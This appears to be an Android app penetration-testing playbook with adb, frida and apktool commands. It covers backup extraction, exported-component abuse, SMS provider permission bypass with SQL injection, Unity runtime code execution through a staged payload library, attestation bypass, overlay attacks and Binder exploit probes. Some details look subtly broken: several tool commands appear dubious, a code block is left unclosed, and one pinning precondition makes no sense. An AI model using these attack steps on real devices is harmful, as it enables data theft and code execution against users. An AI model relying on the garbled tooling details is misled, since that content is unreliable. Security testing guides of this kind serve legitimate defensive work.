# Android APK Assessment Field Playbook

## 1. Static Manifest Triage

**When to use:** Immediately after obtaining the APK, before any dynamic work, to map the attack surface.

1. Extract the APK and decode the manifest.
   ```bash
   apktool d app.apk -o app_out
   aapt2 dump badging app.apk
   aapt2 dump xmltree app.apk --file AndroidManifest.xml
   ```
2. Enumerate Activities, Services, Broadcast Receivers, and Content Providers. Flag every component with `android:exported="true"` or an `<intent-filter>` and no explicit `exported` attribute.
3. For apps targeting API 31+, a missing explicit `android:exported` on any component with an intent filter is an install/runtime error — but an exported component alone is not a finding. You must reach it and prove it does something sensitive without a permission or caller check.
4. Dump exported components for later probing.
   ```bash
   aapt2 dump xmltree app.apk --file AndroidManifest.xml | grep -A3 "E: activity"
   ```
5. Record `targetSdkVersion`, `minSdkVersion`, `debuggable`, `usesCleartextTraffic`, and `networkSecurityConfig`.

| Manifest attribute | What it means | Attack direction |
|---|---|---|
| `debuggable="true"` | Debuggable build | Attaches, `run-as` data access |
| `android:allowBackup` | Backup allowed | Extract app data |
| `android:fullBackupContent` | Legacy backup rules (≤11) | Which files get copied |
| `android:dataExtractionRules` | Android 12+ rules | Cloud backup + device transfer |
| `android:exported` | Reachable by other apps | Component abuse |
| `android:autoVerify` | App Links domain claim | Deep-link redirection |
| `networkSecurityConfig` | Per-domain TLS policy | Cleartext / user CA trust |

**Preconditions:** `apktool`/`aapt2` from Android build-tools on the workstation; APK in scope for testing.

---

## 2. Backup and Data Extraction

**When to use:** App stores credentials, tokens, or session data locally and you want to read it off-device.

1. On Android 12+ (API 31+), `adb backup` is **restricted for non-debuggable apps targeting API 31+**. Do not rely on it there.
2. On older targets or debuggable builds:
   ```bash
   adb backup -f backup.ab com.example.app
   java -jar abe.jar unpack backup.ab backup.tar
   ```
3. On Android 12+, `bmgr backupnow` starts a backup but does **not** produce a readable dump. Use it only to confirm that a backup is attempted and to observe which files the OS claims to back up.
   ```bash
   adb shell bmgr backupnow com.example.app
   ```
4. Read the XML rules the app declares to learn what is actually in scope:
   ```bash
   grep -r "dataExtractionRules\|fullBackupContent" app_out/res/xml/
   ```
5. If `debuggable="true"`, read the sandbox directly with no backup flow at all.
   ```bash
   adb shell run-as com.example.app ls -R /data/data/com.example.app
   adb shell run-as com.example.app cat /data/data/com.example.app/shared_prefs/../databases/app.db > app.db
   ```
6. Check both **cloud-backup** and **device-transfer** rule sets. `allowBackup="true"` alone does not tell you what either path contains.

**Preconditions:** `abe.jar` (Android Backup Extractor) locally; USB debugging enabled; backup path not disabled by policy on the target OS version.

---

## 3. Exported Component Abuse

**When to use:** You have an exported Activity, Service, Receiver, or Provider and need to trigger it from outside the app sandbox.

1. List all exported components with a dedicated tool.
   ```bash
   python3 -m androguard --help
   aapt2 dump xmltree app.apk --file AndroidManifest.xml
   ```
2. Enumerate the activities, services, and receivers of the target package at runtime.
   ```bash
   adb shell cmd package resolve-activity --brief com.example.app
   adb shell dumpsys package com.example.app | grep -A5 "Activity Resolver"
   ```
3. Launch an exported Activity directly with crafted extras.
   ```bash
   adb shell am start -W -n com.example.app/.ExportedActivity --es cmd "id"
   adb shell am start -W -n com.example.app/.ExportedActivity --ez debug true
   ```
4. Probe exported Providers for permission-less read/write.
   ```bash
   adb shell content query --uri content://com.example.app.provider/table
   adb shell content read --uri content://com.example.app.provider/file
   adb shell content update --uri content://com.example.app.provider/table --bind rowid:i1 --bind value:s test
   adb shell content delete --uri content://com.example.app.provider/table --where "id=1"
   ```
5. Trigger exported Receivers.
   ```bash
   adb shell am broadcast -a com.example.app.ACTION --es payload "test"
   adb shell am broadcast -n com.example.app/.Receiver --es key value
   ```
6. Bind to exported Services.
   ```bash
   adb shell am startservice -n com.example.app/.ExportedService --es arg "1"
   adb shell am startservice --user 0 -a com.example.app.ACTION -n com.example.app/.Service
   ```
7. Confirm impact in the app's own UI/logs before reporting.

**Preconditions:** Test device or emulator with the app installed; `adb` shell access.

---

## 4. Content Provider Permission Bypass (OEM ROMs)

**When to use:** Target is an OEM build (OxygenOS/ColorOS/MIUI/OneUI) that ships extra exported providers beyond stock AOSP.

1. Diff the installed package list against stock AOSP providers.
   ```bash
   adb shell pm list packages | grep providers
   adb shell dumpsys package providers | grep -i "Provider{"
   ```
2. Query OEM telephony providers without holding `READ_SMS`.
   ```bash
   adb shell content query --uri content://com.android.providers.telephony/ServiceNumberProvider
   adb shell content query --uri content://com.android.providers.telephony/Carriers
   adb shell content query --uri content://com.android.providers.telephony/Sms
   ```
3. Enumerate tables in the provider to find injectable surfaces.
   ```bash
   adb shell content query --uri content://com.android.providers.telephony/
   ```
4. Test blind SQL injection in `update()` where-parameter handling is weak; confirm by observing row values change out-of-band.
   ```bash
   adb shell content update --uri content://com.android.providers.telephony/xyz --where "id=1 OR 1=1"
   ```
5. Known instance: OnePlus OxygenOS telephony provider permission bypass (CVE-2025-10184) — permission-less SMS read/send.

**Preconditions:** Vulnerable OEM ROM build and version; `adb` shell access; do not use on a device with real SMS you cannot lose.

---

## 5. Deep Links, App Links, and Intent Redirection

**When to use:** The app registers `http/https` intent filters, `android:autoVerify`, or custom URL schemes.

1. Extract declared schemes, hosts, and paths.
   ```bash
   aapt2 dump xmltree app.apk --file AndroidManifest.xml | grep -B2 -A6 "scheme\|host\|pathPrefix"
   ```
2. Force re-verification of domain association.
   ```bash
   adb shell pm verify-app-links --re-verify com.example.app
   adb shell pm get-app-links com.example.app
   ```
3. Launch implicit VIEW intents and watch where they resolve.
   ```bash
   adb shell am start -W -a android.intent.action.VIEW -d "https://example.com/callback?code=test"
   adb shell am start -W -a android.intent.action.VIEW -d "example://callback?code=test"
   ```
4. Test path, query, fragment, and exclusion rules **in that order** — dynamic rules are evaluated sequentially and the first match wins.
5. On Android 15+ with Google services, fetch the dynamic rules the app hosts.
   ```bash
   curl -s https://example.com/.well-known/assetlinks.json
   ```
   Look for `relation_extensions["delegate_permission/common.handle_all_urls"].dynamic_app_link_components`.
6. Compare behavior across Android 14 vs Android 15: Android 14 ignores dynamic rules entirely; an invalid or malformed dynamic rule set on Android 15 can fall back to the broader manifest-declared scope.
7. Check for intent redirection inside the target app: a verified domain does not prove the callback path resolves safely — an app that forwards the received URI to another exported component or loads it in a WebView is redirecting.

**Preconditions:** Two device images (Android 14 and 15+) with Google Play services; `adb`; domain under your control for the assetlinks check, or read access to the target's.

---

## 6. Unity Runtime Exported Activity

**When to use:** The APK contains Unity (`UnityPlayerActivity` / `UnityPlayerGameActivity`) and the activity is exported.

1. Confirm the Unity bridge is present and exported.
   ```bash
   aapt2 dump xmltree app.apk --file AndroidManifest.xml | grep -i unity
   ```
2. Look for the CLI extras bridge — exported extras handled by the Unity runtime.
3. Pass the pre-init library argument to reach a `dlopen()` before runtime init.
   ```bash
   adb shell am start -W -n com.example.app/.UnityPlayerActivity --esa unity "-xrsdk-pre-init-library /data/local/tmp/libpayload.so"
   ```
4. Confirm code execution by writing a marker file from the loaded library and reading it back.
   ```bash
   adb shell ls -l /data/local/tmp/
   ```
5. Known instance: CVE-2025-59489, arbitrary code execution in Unity Runtime.

**Preconditions:** Unity-based app with an exported Unity activity; an ABI-matched shared object staged at `/data/local/tmp/` (`adb push libpayload.so /data/local/tmp/`); `adb shell` write access to the path.

---

## 7. WebView and JavaScript Bridge Abuse

**When to use:** The app uses `addJavascriptInterface`, `loadData`, `loadDataWithBaseURL`, or `setAllowFileAccess`/`setAllowUniversalAccessFromFileURLs`.

1. Locate bridge registrations and file-access settings.
   ```bash
   grep -rn "addJavascriptInterface\|setAllowFileAccess\|setAllowUniversalAccessFromFileURLs\|loadData" app_out/
   ```
2. Identify `@JavascriptInterface`-annotated methods and their parameters.
3. Attempt to reach them from a page loaded inside the app's WebView (deep link with attacker-controlled parameters, or a controlled web origin).
4. Escalate file reads through a `file://` origin if `setAllowUniversalAccessFromFileURLs` is enabled.
5. Confirm RCE/XSS by observing a filesystem read or JS evaluation result in the app process.

**Preconditions:** Ability to deliver a URL to the app's WebView (deep link, or a controlled web origin).

---

## 8. Play Integrity / SafetyNet Bypass

**When to use:** The app gates functionality on device attestation and you need to reach the protected surface.

1. Determine which attestation API the app uses.
   ```bash
   grep -rn "PlayIntegrity\|SafetyNet\|safetynet" app_out/smali*/
   ```
2. Check whether the **backend** consumes the verdict, or only the client. A client-only check is bypassable by definition; a backend-enforced verdict needs a forged token.
3. Runtime hooks:
   ```bash
   frida -U -f com.example.app -l hook_playintegrity.js --no-pause
   ```
4. Root/patch stack options: Frida Gadget, MagiskIntegrityFix, Integrity-faker.
5. Network-level replay: capture the attestation request and replay a valid token, or MITM the token endpoint.
6. On Play Integrity Fix forks ≥17.x, `playcurl` is embedded; combination stacks are required for `DEVICE` / `STRONG` verdicts: ZygiskNext + PIF + ZygiskAssistant/TrickyStore.

**Preconditions:** Rooted device or emulator with a matching-integrity spoofing stack; Frida 17+; authorization to test the protected feature.

---

## 9. Runtime Instrumentation

**When to use:** You need runtime values (tokens, keys, decrypted strings) or want to bypass client-side checks.

1. Install the instrumentation stack.
   ```bash
   pip install objection
   frida --version
   ```
2. Enumerate classes and methods.
   ```bash
   objection -g com.example.app explore
   frida -U -n com.example.app -e "Java.perform(function(){console.log(Java.enumerateLoadedClasses())})"
   ```
3. Hook interesting functions and dump arguments.
   ```bash
   frida -U -f com.example.app -l hook_crypto.js --no-pause
   ```
4. Use system-wide tracing when the interesting logic is outside the app process.
   ```bash
   adb shell perfetto -o /data/misc/perfetto-traces/trace -t 10s
   adb shell simpleperf record -p<pid> -g --duration 10
   ```
5. Toolchain notes: Objection > 2.0, Frida 17+ for Android 16 and ART offset fixes, NowSecure-Tracer for 2024-era builds.

**Preconditions:** Rooted device or emulator with matching ABI; Frida server matching the client version.

---

## 10. Tapjacking, TapTrap, and Overlay Attacks

**When to use:** The app performs security-relevant actions on tap (payments, permission grants, password entry) and you need to hijack or deceive the tap.

1. Check for `filterTouchesWhenObscured` on sensitive views and for `FLAG_WINDOW_IS_OBSCURED` handling.
 ```bash
   grep -rn "filterTouchesWhenObscured\|setHideOverlayWindows\|HIDE_OVERLAY_WINDOWS" app_out/
   ```
2. Overlay attack: a malicious app with `SYSTEM_ALERT_WINDOW` draws a transparent view over the target button.
   ```bash
   adb shell appops set com.attacker.app SYSTEM_ALERT_WINDOW allow
   adb shell am start -n com.attacker.app/.OverlayActivity
   ```
3. Accessibility Service abuse: request an accessibility service to auto-grant permissions or read on-screen data.
4. TapTrap: animation-driven tapjacking that needs **no** overlay permission. Drive it by layering animated decoys over the target activity and observing whether the user-visible hint and the touched element diverge.
5. Test on Android 15+ as well — legacy overlay-permission assumptions no longer hold.

**Preconditions:** Test device; a controlled overlay/accessibility app under your control; user interaction or scripted tap injection for TapTrap.

---

## 11. Traffic Interception and Cleartext Review

**When to use:** The app talks to a backend; you want to see what it sends and whether it can be tampered with.

1. Inspect the Network Security Config.
   ```bash
   grep -rn "cleartextTrafficPermitted\|network-security-config" app_out/res/xml/
   ```
2. Install a proxy CA on the test device and set the proxy.
   ```bash
   adb shell settings put global http_proxy 10.0.0.1:8080
   ```
3. Confirm whether user-installed CAs are trusted by the app's config (`<certificates src="user"/>`); if only `system` is trusted, patching the trust store or hooking `TrustManager` is required.
4. Capture traffic with mitmproxy/Charles/Burp and review for cleartext, weak crypto, and injectable parameters.
5. Check for certificate pinning and, if present, pin-bypass with Frida or patch the APK's `network_security_config`.

**Preconditions:** Proxy on a reachable host; device on the same network; time-based UI manipulation (frida) may be needed for pinning.

---

## 12. Obfuscation, Native Code, and Third-Party Libraries

**When to use:** The APK is obfuscated, or native code is present and you need to read strings or find vulnerable bundled libraries.

1. Detect the obfuscator and framework in one pass.
   ```bash
   apktool d app.apk -o app_out
   ls app_out/lib/
   strings app.apk | grep -i "flutter\|react\|capacitor\|ionic\|unity"
   ```
2. Cross-platform bundle extraction and diffing.
   ```bash
   flutter-packer --input lib/arm64-v8a/libapp.so --output libapp.dill
   fluttersign --input lib/app.so --output libapp.dill
   rn-differ --old old.apk --new new.apk
   ```
3. Scan bundled native libraries for known CVEs (e.g. `libwebp` CVE-2023-4863, `libpng`).
4. Verify native libraries are compiled as PIE where the platform requires it.
   ```bash
   readelf -h app_out/lib/arm64-v8a/libnative.so | grep Type
   ```
5. Smali editing for instrumentation.
   ```bash
   apktool b app_out -o patched.apk
   apksigner sign --ks keystore.jks --out signed.apk patched.apk
   ```
6. Static analysis engines for breadth, manual review for confirmation.
   ```bash
   semgrep --config mobile .
   pithus scan app.apk
   mobsfscan ```

**Preconditions:** `apktool`, `apksigner`, JDK; matching ABI directory for native inspection.

---

## 13. String and Secret Search

**When to use:** Fastest path to hard-coded credentials, API endpoints, and crypto usage.

1. Grep decoded output for secrets and endpoints.
   ```bash
   grep -rniE "api[_-]?key|secret|password|token|bearer|private[_-]key" app_out/
   grep -rnoE "https?://[a-zA-Z0-9._/-]+" app_out/ | sort -u
   ```
2. Extract strings from native libraries and assets.
   ```bash
   strings -n 8 app_out/lib/arm64-v8a/*.so | grep -iE "key|secret|http|firebase|jwt"
   find app_out/assets -type f | head -50
   ```
3. Audit Firebase usage specifically — database rules, storage rules, API keys, and default project buckets.
   ```bash
   grep -rn "firebaseio.com\|firebasestorage\|google-services.json" app_out/
   ```
4. Review cryptographic API usage for weak algorithms (DES/ECB/MD5, static IVs, `TrustAll` certificate validation).

**Preconditions:** `apktool` output directory.

---

## 14. Runtime Data Storage Inspection

**When to use:** You need to see what the app persists on disk.

1. Locate databases, shared preferences, and files.
   ```bash
   adb shell run-as com.example.app find /data/data/com.example.app -type f 2>/dev/null
   adb shell run-as com.example.app ls -la /data/data/com.example.app/databases
   ```
2. Pull and read SQLite databases.
   ```bash
   adb shell run-as com.example.app cat /data/data/com.example.app/databases/app.db > app.db
   sqlite3 app.db ".tables"
   sqlite3 app.db "select * from sessions;"
   ```
3. Check external storage writes.
   ```bash
   adb shell ls -R /sdcard/Android/data/com.example.app/
   ```
4. Review logs for sensitive leakage (Stack traces, tokens, PII).
   ```bash
   adb logcat -d | grep -i "com.example.app\|Exception\|token"
   ```

**Preconditions:** `run-as` requires `debuggable="true"`; otherwise use a rooted device.

---

## 15. Binder-Level Privilege Escalation Probes

**When to use:** You suspect kernel/Binder surface bugs on the target build and fuzzing/PoC use is authorized.

1. Record the kernel and build fingerprints.
   ```bash
   adb shell uname -a
   adb shell getprop ro.build.fingerprint
   ```
2. Enumerate Binder transactions and services.
   ```bash
   adb shell dumpsys binder_calls_stats
   adb shell service list
   ```
3. Match the build against known Binder LPE advisories (e.g. CVE-2023-20963, CVE-2023-20928) for version windows.
4. Run kernel fuzzers or published PoCs only within the authorized scope and only on a disposable device.

**Preconditions:** Explicit written authorization for kernel exploitation; disposable device; known-good PoC/ fuzzer build.

---

## 16. Environment Preparation

**When to use:** Before any dynamic step, to pick an environment that matches the target's threat model.

| Environment | Use for |
|---|---|
| Physical device, stock ROM | Baseline behavior, hardware attestation, OEM bugs |
| Physical device, rooted | Instrumentation, backup/data access, integrity bypass |
| Emulator (API level matched) | Reproducible static/dynamic analysis, clean baselines |
| Networked VM / online device | Real backend integration, MITM, multi-account flows |

1. Confirm the app installs and runs to the point of interest.
   ```bash
   adb install -r app.apk
   adb shell monkey -p com.example.app 1
   ```
2. Match emulator API level to `targetSdkVersion` where behavior differs by OS version (backup rules, App Links, overlay permissions).

**Preconditions:** Device farm, emulator images, or physical devices sized to the scope.
